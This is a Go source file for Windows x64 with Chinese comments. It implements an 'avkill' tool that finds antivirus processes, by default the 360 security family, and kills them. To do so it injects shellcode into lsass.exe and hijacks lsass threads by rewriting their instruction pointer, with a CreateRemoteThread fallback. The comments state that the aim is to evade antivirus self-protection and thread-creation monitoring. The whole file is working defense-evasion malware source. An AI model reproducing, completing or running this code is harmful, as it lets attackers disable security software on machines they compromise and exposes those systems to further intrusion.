//go:build windows

// avkill 是 AVKiller 思路的 Windows x64 实现：
//
// 以管理员/SYSTEM 身份运行，循环发现目标杀软进程，把一段「终止指定 PID」的
// Shellcode 注入 lsass.exe，并让 lsass 内的线程去调用 OpenProcess +
// TerminateProcess。终止动作发生在 lsass 上下文中，安全软件的自保护通常
// 不会拦截这个受信任的系统进程。
//
// 注入方式：
//   - hijack（默认）：挂起 lsass 的一个工作线程，把 RIP 改到 Shellcode 后恢复，
//     与 AVKiller 的线程劫持一致，规避 CreateRemoteThread 类监控；
//   - thread：CreateRemoteThread，行为更轻但更容易被内核回调发现。
//
// Shellcode 末尾 Sleep(INFINITE) 常驻不返回，因此每次终止消耗 lsass 一个线程；
// Shellcode 需要的 API 绝对地址按「本机模块 RVA + lsass 模块基址」换算，
// 不假设 ASLR 基址跨进程相同。
//
// 构建（在 aspartame-core 下）：
//
//	bash scripts/build-avkill-legacy.sh
//
// 必须用 Go 1.20.x 构建：Go 1.21+ 的 Windows PE 固定写入
// MajorSubsystemVersion=10.0，Windows 7 / Server 2008 R2 会报
// “不是有效的 Win32 应用程序”。脚本会固定工具链并校验 PE 子系统版本。
//
// 仅支持 64 位 Windows；需要 SeDebugPrivilege（管理员）。lsass 开启
// RunAsPPL/LSA Protection 时 OpenProcess 会被拒绝，本工具无法绕过。
package main

import (
	"encoding/binary"
	"errors"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"sort"
	"strings"
	"time"
	"unsafe"

	"aspartame/internal/engine/avkill/stub"

	"golang.org/x/sys/windows"
)

const (
	processAllAccess     = 0x1F0FFF
	memCommitReserve     = 0x3000
	pageExecuteReadWrite = 0x40

	contextAMD64         = 0x00100000
	contextControl       = 0x00000001
	contextInteger       = 0x00000002
	contextFloatingPoint = 0x00000008
	contextFull          = contextAMD64 | contextControl | contextInteger | contextFloatingPoint
	contextSize          = 0x4D0
	contextFlagsOffset   = 0x30
	contextRipOffset     = 0xF8

	threadGetSetContext = 0x0002 | 0x0008 | 0x0010 | 0x0040 // SUSPEND_RESUME|GET_CONTEXT|SET_CONTEXT|QUERY_INFORMATION

	pebLdrOffset              = 0x18
	pebLdrInLoadOrderListOff  = 0x10
	ldrEntryDllBaseOffset     = 0x30
	ldrEntrySizeOfImageOffset = 0x40
	ldrEntryBaseDllNameOffset = 0x58
	maxModules                = 512
	maxImageNameLen           = 0x400
)

var (
	ntdll    = windows.NewLazySystemDLL("ntdll.dll")
	kernel32 = windows.NewLazySystemDLL("kernel32.dll")

	procNtQueryInformationProcess = ntdll.NewProc("NtQueryInformationProcess")
	procVirtualAllocEx            = kernel32.NewProc("VirtualAllocEx")
	procCreateRemoteThread        = kernel32.NewProc("CreateRemoteThread")
	procSuspendThread             = kernel32.NewProc("SuspendThread")
	procGetThreadContext          = kernel32.NewProc("GetThreadContext")
	procSetThreadContext          = kernel32.NewProc("SetThreadContext")
)

// 绝不碰的关键进程（防止误杀导致系统重启）。
var critical = map[string]bool{
	"system": true, "smss.exe": true, "csrss.exe": true, "wininit.exe": true,
	"services.exe": true, "winlogon.exe": true, "lsass.exe": true, "svchost.exe": true,
	"fontdrvhost.exe": true, "dwm.exe": true, "spoolsv.exe": true,
}

// fallbackNames 在没有 -names 时的默认目标（与 AVKiller 相同的 360 家族）。
var fallbackNames = []string{
	"360rp.exe", "360rps.exe", "360sd.exe", "360tray.exe", "ZhuDongFangYu.exe",
}

var logStart = time.Now()

func logf(format string, args ...any) {
	fmt.Printf("[%s] "+format+"\n", append([]any{time.Since(logStart).Round(time.Millisecond)}, args...)...)
}

func main() {
	namesFlag := flag.String("names", "", "comma separated process image names (default: 360 family)")
	intervalMS := flag.Int("interval", 500, "poll interval in milliseconds")
	mode := flag.String("mode", "hijack", "injection trigger: hijack|thread")
	threads := flag.Int("threads", 2, "hijack threads per kill (hijack mode; some threads may be blocked in kernel waits)")
	once := flag.Bool("once", false, "kill all current matches once, then exit")
	check := flag.Bool("check", false, "verify privileges and lsass access, then exit")
	flag.Parse()

	names := parseNames(*namesFlag)
	if len(names) == 0 {
		names = mergeNames(fallbackNames)
	} else {
		names = mergeNames(names)
	}
	if len(names) == 0 {
		logf("AVKILL ERROR no target process names")
		os.Exit(2)
	}
	m := strings.ToLower(strings.TrimSpace(*mode))
	if m != "hijack" && m != "thread" {
		logf("AVKILL ERROR unsupported mode %q (hijack|thread)", *mode)
		os.Exit(2)
	}
	if *intervalMS < 100 {
		*intervalMS = 100
	}
	if *intervalMS > 60000 {
		*intervalMS = 60000
	}
	if *threads < 1 {
		*threads = 1
	}
	if *threads > 8 {
		*threads = 8
	}

	if err := enableDebugPrivilege(); err != nil {
		logf("AVKILL WARN SeDebugPrivilege: %v", err)
	}

	lsassPID, err := findLsass()
	if err != nil {
		logf("AVKILL ERROR %v", err)
		os.Exit(3)
	}
	in, err := newInjector(lsassPID, m, *threads)
	if err != nil {
		logf("AVKILL ERROR %v", err)
		os.Exit(4)
	}
	defer in.close()
	logf("lsass pid=%d stub=%#x apis(open=%#x term=%#x close=%#x sleep=%#x)",
		lsassPID, in.slotBase, in.apis.OpenProcess, in.apis.TerminateProcess, in.apis.CloseHandle, in.apis.Sleep)

	if *check {
		logf("AVKILL CHECK OK pid=%d user=%s lsass=%d targets=%s", os.Getpid(), userString(), lsassPID, strings.Join(names, ","))
		return
	}

	logf("AVKILL READY pid=%d user=%s lsass=%d mode=%s interval=%dms threads=%d names=%s",
		os.Getpid(), userString(), lsassPID, m, *intervalMS, *threads, strings.Join(names, ","))

	targets := make(map[string]bool, len(names))
	for _, n := range names {
		targets[strings.ToLower(n)] = true
	}
	attempted := map[uint32]time.Time{}
	reported := map[uint32]string{}
	interval := time.Duration(*intervalMS) * time.Millisecond

	total := 0
	for {
		procs, err := listProcesses()
		if err != nil {
			logf("AVKILL WARN snapshot: %v", err)
		}
		seen := map[uint32]bool{}
		for _, p := range procs {
			lower := strings.ToLower(p.Name)
			if !targets[lower] || critical[lower] {
				continue
			}
			seen[p.PID] = true
			if t, ok := attempted[p.PID]; ok && time.Since(t) < 2*interval {
				continue
			}
			attempted[p.PID] = time.Now()
			if err := in.kill(p.PID); err != nil {
				reason := err.Error()
				if reported[p.PID] != reason {
					reported[p.PID] = reason
					logf("AVKILL FAIL pid=%d name=%s err=%s", p.PID, p.Name, reason)
				}
				continue
			}
			if !processGone(p.PID, 1200*time.Millisecond) {
				reason := "terminate not effective (self-protection or PPL?)"
				if reported[p.PID] != reason {
					reported[p.PID] = reason
					logf("AVKILL FAIL pid=%d name=%s err=%s", p.PID, p.Name, reason)
				}
				continue
			}
			delete(reported, p.PID)
			total++
			logf("AVKILL KILL pid=%d name=%s total=%d", p.PID, p.Name, total)
		}
		for pid := range attempted {
			if !seen[pid] {
				delete(attempted, pid)
				delete(reported, pid)
			}
		}
		if *once {
			logf("AVKILL DONE killed=%d", total)
			return
		}
		time.Sleep(interval)
	}
}

func userString() string {
	user, domain := os.Getenv("USERNAME"), os.Getenv("USERDOMAIN")
	if domain != "" {
		return domain + `\` + user
	}
	return user
}

func parseNames(raw string) []string {
	fields := strings.FieldsFunc(raw, func(r rune) bool {
		return r == ',' || r == ';' || r == '|' || r == '\n' || r == '\r' || r == '\t'
	})
	out := make([]string, 0, len(fields))
	for _, f := range fields {
		name := strings.TrimSpace(strings.Trim(f, `"'`))
		if i := strings.LastIndexAny(name, `\/`); i >= 0 {
			name = name[i+1:]
		}
		if name == "" || strings.ContainsAny(name, `*?<>:"|`) {
			continue
		}
		if !strings.Contains(name, ".") {
			name += ".exe"
		}
		if critical[strings.ToLower(name)] {
			continue
		}
		out = append(out, name)
	}
	return out
}

func mergeNames(lists ...[]string) []string {
	seen := map[string]bool{}
	var out []string
	for _, list := range lists {
		for _, n := range list {
			key := strings.ToLower(n)
			if seen[key] {
				continue
			}
			seen[key] = true
			out = append(out, n)
		}
	}
	sort.Slice(out, func(i, j int) bool { return strings.ToLower(out[i]) < strings.ToLower(out[j]) })
	return out
}

func enableDebugPrivilege() error {
	self, _ := windows.GetCurrentProcess()
	var tok windows.Token
	if err := windows.OpenProcessToken(self, windows.TOKEN_ADJUST_PRIVILEGES|windows.TOKEN_QUERY, &tok); err != nil {
		return err
	}
	defer tok.Close()
	name, err := windows.UTF16PtrFromString("SeDebugPrivilege")
	if err != nil {
		return err
	}
	var luid windows.LUID
	if err := windows.LookupPrivilegeValue(nil, name, &luid); err != nil {
		return err
	}
	tp := windows.Tokenprivileges{PrivilegeCount: 1}
	tp.Privileges[0].Luid = luid
	tp.Privileges[0].Attributes = windows.SE_PRIVILEGE_ENABLED
	return windows.AdjustTokenPrivileges(tok, false, &tp, 0, nil, nil)
}

type procInfo struct {
	PID  uint32
	Name string
}

func listProcesses() ([]procInfo, error) {
	snap, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPPROCESS, 0)
	if err != nil {
		return nil, err
	}
	defer windows.CloseHandle(snap)
	var pe windows.ProcessEntry32
	pe.Size = uint32(unsafe.Sizeof(pe))
	if err := windows.Process32First(snap, &pe); err != nil {
		return nil, err
	}
	var out []procInfo
	for {
		out = append(out, procInfo{PID: pe.ProcessID, Name: windows.UTF16ToString(pe.ExeFile[:])})
		if err := windows.Process32Next(snap, &pe); err != nil {
			if errors.Is(err, windows.ERROR_NO_MORE_FILES) {
				break
			}
			return out, err
		}
	}
	return out, nil
}

func findLsass() (uint32, error) {
	procs, err := listProcesses()
	if err != nil {
		return 0, fmt.Errorf("枚举进程失败: %w", err)
	}
	for _, p := range procs {
		if strings.EqualFold(p.Name, "lsass.exe") {
			if p.PID == 0 {
				continue
			}
			return p.PID, nil
		}
	}
	return 0, errors.New("未找到 lsass.exe")
}

type processBasicInformation struct {
	ExitStatus                   uintptr
	PebBaseAddress               uintptr
	AffinityMask                 uintptr
	BasePriority                 uintptr
	UniqueProcessID              uintptr
	InheritedFromUniqueProcessID uintptr
}

type moduleInfo struct {
	Base uint64
	Size uint64
	Name string
}

func readBytes(h windows.Handle, addr uint64, n int) ([]byte, error) {
	if n <= 0 {
		return nil, errors.New("empty read")
	}
	buf := make([]byte, n)
	var got uintptr
	if err := windows.ReadProcessMemory(h, uintptr(addr), &buf[0], uintptr(n), &got); err != nil {
		return nil, err
	}
	if got != uintptr(n) {
		return nil, fmt.Errorf("short read %d/%d", got, n)
	}
	return buf, nil
}

func readU64(h windows.Handle, addr uint64) (uint64, error) {
	b, err := readBytes(h, addr, 8)
	if err != nil {
		return 0, err
	}
	return binary.LittleEndian.Uint64(b), nil
}

func readU16(h windows.Handle, addr uint64) (uint16, error) {
	b, err := readBytes(h, addr, 2)
	if err != nil {
		return 0, err
	}
	return binary.LittleEndian.Uint16(b), nil
}

func readUnicodeString(h windows.Handle, addr uint64) string {
	length, err := readU16(h, addr)
	if err != nil || length == 0 || length > maxImageNameLen || length%2 != 0 {
		return ""
	}
	buffer, err := readU64(h, addr+8)
	if err != nil || buffer < 0x10000 {
		return ""
	}
	b, err := readBytes(h, buffer, int(length))
	if err != nil {
		return ""
	}
	u16 := make([]uint16, length/2)
	for i := range u16 {
		u16[i] = binary.LittleEndian.Uint16(b[i*2:])
	}
	return windows.UTF16ToString(u16)
}

// modules 通过 PEB → Ldr → InLoadOrderModuleList 枚举目标进程模块。
func modules(h windows.Handle) ([]moduleInfo, error) {
	var pbi processBasicInformation
	ret, _, callErr := procNtQueryInformationProcess.Call(
		uintptr(h), 0, uintptr(unsafe.Pointer(&pbi)), unsafe.Sizeof(pbi), 0)
	if ret != 0 {
		return nil, fmt.Errorf("NtQueryInformationProcess: %#x %v", ret, callErr)
	}
	peb := uint64(pbi.PebBaseAddress)
	if peb < 0x10000 {
		return nil, errors.New("invalid PEB address")
	}
	ldr, err := readU64(h, peb+pebLdrOffset)
	if err != nil || ldr < 0x10000 {
		return nil, fmt.Errorf("read PEB.Ldr: %v", err)
	}
	head, err := readU64(h, ldr+pebLdrInLoadOrderListOff)
	if err != nil || head < 0x10000 {
		return nil, fmt.Errorf("read Ldr.InLoadOrderModuleList: %v", err)
	}
	cur := head
	out := make([]moduleInfo, 0, 64)
	for i := 0; i < maxModules; i++ {
		base, err := readU64(h, cur+ldrEntryDllBaseOffset)
		if err != nil {
			return out, err
		}
		size, _ := readU64(h, cur+ldrEntrySizeOfImageOffset)
		name := readUnicodeString(h, cur+ldrEntryBaseDllNameOffset)
		if base != 0 && name != "" {
			out = append(out, moduleInfo{Base: base, Size: size, Name: name})
		}
		next, err := readU64(h, cur)
		if err != nil || next == 0 || next == head {
			break
		}
		cur = next
	}
	if len(out) == 0 {
		return nil, errors.New("module list empty")
	}
	return out, nil
}

func findModule(list []moduleInfo, name string) (moduleInfo, bool) {
	want := strings.ToLower(filepath.Base(name))
	for _, m := range list {
		if strings.ToLower(filepath.Base(m.Name)) == want {
			return m, true
		}
	}
	return moduleInfo{}, false
}

func moduleContaining(list []moduleInfo, addr uint64) (moduleInfo, bool) {
	for _, m := range list {
		if m.Size == 0 || addr < m.Base {
			continue
		}
		if addr < m.Base+m.Size {
			return m, true
		}
	}
	return moduleInfo{}, false
}

// resolveRemoteAPIs 把本机解析到的函数地址换算成 lsass 内的等价地址：
// 先定位函数属于哪个模块（kernel32 的导出常转发到 kernelbase），
// 再按「远端同名模块基址 + 模块内偏移」换算，避免假设跨进程基址相同。
func resolveRemoteAPIs(local, remote []moduleInfo) (stub.Addresses, error) {
	var out stub.Addresses
	specs := []struct {
		name string
		dst  *uint64
	}{
		{"OpenProcess", &out.OpenProcess},
		{"TerminateProcess", &out.TerminateProcess},
		{"CloseHandle", &out.CloseHandle},
		{"Sleep", &out.Sleep},
	}
	for _, spec := range specs {
		name := spec.name
		proc := kernel32.NewProc(name)
		if err := proc.Find(); err != nil {
			return out, fmt.Errorf("找不到 kernel32!%s: %w", name, err)
		}
		addr := uint64(proc.Addr())
		localMod, ok := moduleContaining(local, addr)
		if !ok {
			return out, fmt.Errorf("%s 地址不属于任何本机模块", name)
		}
		remoteMod, ok := findModule(remote, localMod.Name)
		if !ok {
			return out, fmt.Errorf("lsass 未加载模块 %s", localMod.Name)
		}
		*spec.dst = remoteMod.Base + (addr - localMod.Base)
	}
	return out, nil
}

const (
	// stubSlots 是 lsass 内预分配的 Shellcode 槽位数（轮转使用，避免复用竞态）。
	stubSlots = 32
)

type injector struct {
	lsassPID    uint32
	proc        windows.Handle
	slotBase    uint64
	slotNext    int
	apis        stub.Addresses
	mode        string
	threads     int
	usedThreads map[uint32]bool
}

func newInjector(lsassPID uint32, mode string, threads int) (*injector, error) {
	h, err := windows.OpenProcess(processAllAccess, false, lsassPID)
	if err != nil {
		hint := "（可能是权限不足）"
		if errors.Is(err, windows.ERROR_ACCESS_DENIED) {
			hint = "（ACCESS_DENIED：请以管理员/SYSTEM 运行；若 lsass 开启了 RunAsPPL/LSA Protection，此方法无法注入）"
		}
		return nil, fmt.Errorf("OpenProcess(lsass %d) 失败: %w%s", lsassPID, err, hint)
	}
	in := &injector{lsassPID: lsassPID, proc: h, mode: mode, threads: threads, usedThreads: map[uint32]bool{}}

	self, err := windows.GetCurrentProcess()
	if err != nil {
		in.close()
		return nil, fmt.Errorf("GetCurrentProcess: %w", err)
	}
	localMods, err := modules(self)
	if err != nil {
		in.close()
		return nil, fmt.Errorf("枚举本机模块失败: %w", err)
	}
	remoteMods, err := modules(h)
	if err != nil {
		in.close()
		return nil, fmt.Errorf("枚举 lsass 模块失败: %w", err)
	}
	in.apis, err = resolveRemoteAPIs(localMods, remoteMods)
	if err != nil {
		in.close()
		return nil, err
	}
	size := uintptr(stub.Size * stubSlots)
	addr, _, callErr := procVirtualAllocEx.Call(uintptr(h), 0, size, memCommitReserve, pageExecuteReadWrite)
	if addr == 0 {
		in.close()
		return nil, fmt.Errorf("VirtualAllocEx(lsass) 失败: %v", callErr)
	}
	in.slotBase = uint64(addr)
	return in, nil
}

func (in *injector) close() {
	if in.proc != 0 {
		_ = windows.CloseHandle(in.proc)
		in.proc = 0
	}
}

func (in *injector) kill(pid uint32) error {
	slot := in.slotBase + uint64(in.slotNext*stub.Size)
	in.slotNext = (in.slotNext + 1) % stubSlots
	blob := stub.Build(pid, in.apis)
	var written uintptr
	if err := windows.WriteProcessMemory(in.proc, uintptr(slot), &blob[0], uintptr(len(blob)), &written); err != nil {
		return fmt.Errorf("WriteProcessMemory: %w", err)
	}
	if written != uintptr(len(blob)) {
		return fmt.Errorf("WriteProcessMemory 短写 %d/%d", written, len(blob))
	}
	if in.mode == "thread" {
		return in.triggerThread(slot)
	}
	herr := in.triggerHijack(slot)
	if herr == nil {
		return nil
	}
	// 线程池耗尽/全部忙碌时退回 CreateRemoteThread，保证功能不中断（隐蔽性下降）。
	if terr := in.triggerThread(slot); terr == nil {
		logf("WARN hijack unavailable (%v), fell back to CreateRemoteThread", herr)
		return nil
	}
	return herr
}

func (in *injector) triggerThread(stubAddr uint64) error {
	var tid uint32
	ret, _, callErr := procCreateRemoteThread.Call(
		uintptr(in.proc), 0, 0, uintptr(stubAddr), 0, 0,
		uintptr(unsafe.Pointer(&tid)))
	if ret == 0 {
		return fmt.Errorf("CreateRemoteThread: %v", callErr)
	}
	_ = windows.CloseHandle(windows.Handle(ret))
	return nil
}

// triggerHijack 挂起并改写最多 in.threads 个 lsass 线程的 RIP。
// 部分线程可能阻塞在长内核等待里，晚些才执行到 Shellcode；多挂几个提高命中率
// （与 AVKiller 一次劫持多个线程的做法一致）。
func (in *injector) triggerHijack(stubAddr uint64) error {
	snap, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPTHREAD, 0)
	if err != nil {
		return fmt.Errorf("线程快照失败: %w", err)
	}
	defer windows.CloseHandle(snap)

	var te windows.ThreadEntry32
	te.Size = uint32(unsafe.Sizeof(te))
	if err := windows.Thread32First(snap, &te); err != nil {
		return err
	}
	hijacked := 0
	var lastErr error
	for {
		if te.OwnerProcessID == in.lsassPID && !in.usedThreads[te.ThreadID] {
			if err := in.hijackThread(te.ThreadID, stubAddr); err == nil {
				in.usedThreads[te.ThreadID] = true
				hijacked++
				if hijacked >= in.threads {
					return nil
				}
			} else if !errors.Is(err, errThreadBusy) {
				lastErr = err
			}
		}
		if err := windows.Thread32Next(snap, &te); err != nil {
			if errors.Is(err, windows.ERROR_NO_MORE_FILES) {
				break
			}
			return err
		}
	}
	if hijacked == 0 {
		if lastErr != nil {
			return lastErr
		}
		return errors.New("lsass 中没有可劫持的空闲线程")
	}
	return nil
}

var errThreadBusy = errors.New("thread busy")

func (in *injector) hijackThread(tid uint32, stubAddr uint64) error {
	th, err := windows.OpenThread(threadGetSetContext, false, tid)
	if err != nil {
		return fmt.Errorf("OpenThread(%d): %w", tid, err)
	}
	defer windows.CloseHandle(th)

	prev, _, _ := procSuspendThread.Call(uintptr(th))
	if prev == 0xFFFFFFFF {
		return errThreadBusy
	}
	resume := func() { _, _ = windows.ResumeThread(th) }

	ctx, release := newAlignedContext()
	defer release()
	binary.LittleEndian.PutUint32(ctx[contextFlagsOffset:], contextFull)
	ret, _, callErr := procGetThreadContext.Call(uintptr(th), uintptr(unsafe.Pointer(&ctx[0])))
	if ret == 0 {
		resume()
		return fmt.Errorf("GetThreadContext(%d): %v", tid, callErr)
	}
	binary.LittleEndian.PutUint64(ctx[contextRipOffset:], stubAddr)
	ret, _, callErr = procSetThreadContext.Call(uintptr(th), uintptr(unsafe.Pointer(&ctx[0])))
	resume()
	if ret == 0 {
		return fmt.Errorf("SetThreadContext(%d): %v", tid, callErr)
	}
	return nil
}

// processGone 在超时内等待目标进程退出（SYNCHRONIZE 打不开时退回进程快照）。
func processGone(pid uint32, timeout time.Duration) bool {
	h, err := windows.OpenProcess(windows.SYNCHRONIZE, false, pid)
	if err == nil {
		defer windows.CloseHandle(h)
		ev, _ := windows.WaitForSingleObject(h, uint32(timeout.Milliseconds()))
		return ev == windows.WAIT_OBJECT_0
	}
	deadline := time.Now().Add(timeout)
	for {
		procs, lerr := listProcesses()
		if lerr == nil {
			found := false
			for _, p := range procs {
				if p.PID == pid {
					found = true
					break
				}
			}
			if !found {
				return true
			}
		}
		if time.Now().After(deadline) {
			return false
		}
		time.Sleep(150 * time.Millisecond)
	}
}

// newAlignedContext 返回 16 字节对齐的 CONTEXT 缓冲区（Get/SetThreadContext 要求）。
// 以 uint64 数组申请，相邻元素必有一个落在 16 字节边界上。
func newAlignedContext() ([]byte, func()) {
	buf := make([]uint64, contextSize/8+2)
	p := unsafe.Pointer(&buf[0])
	if uintptr(p)%16 != 0 {
		p = unsafe.Pointer(&buf[1])
	}
	return unsafe.Slice((*byte)(p), contextSize), func() { runtime.KeepAlive(buf) }
}
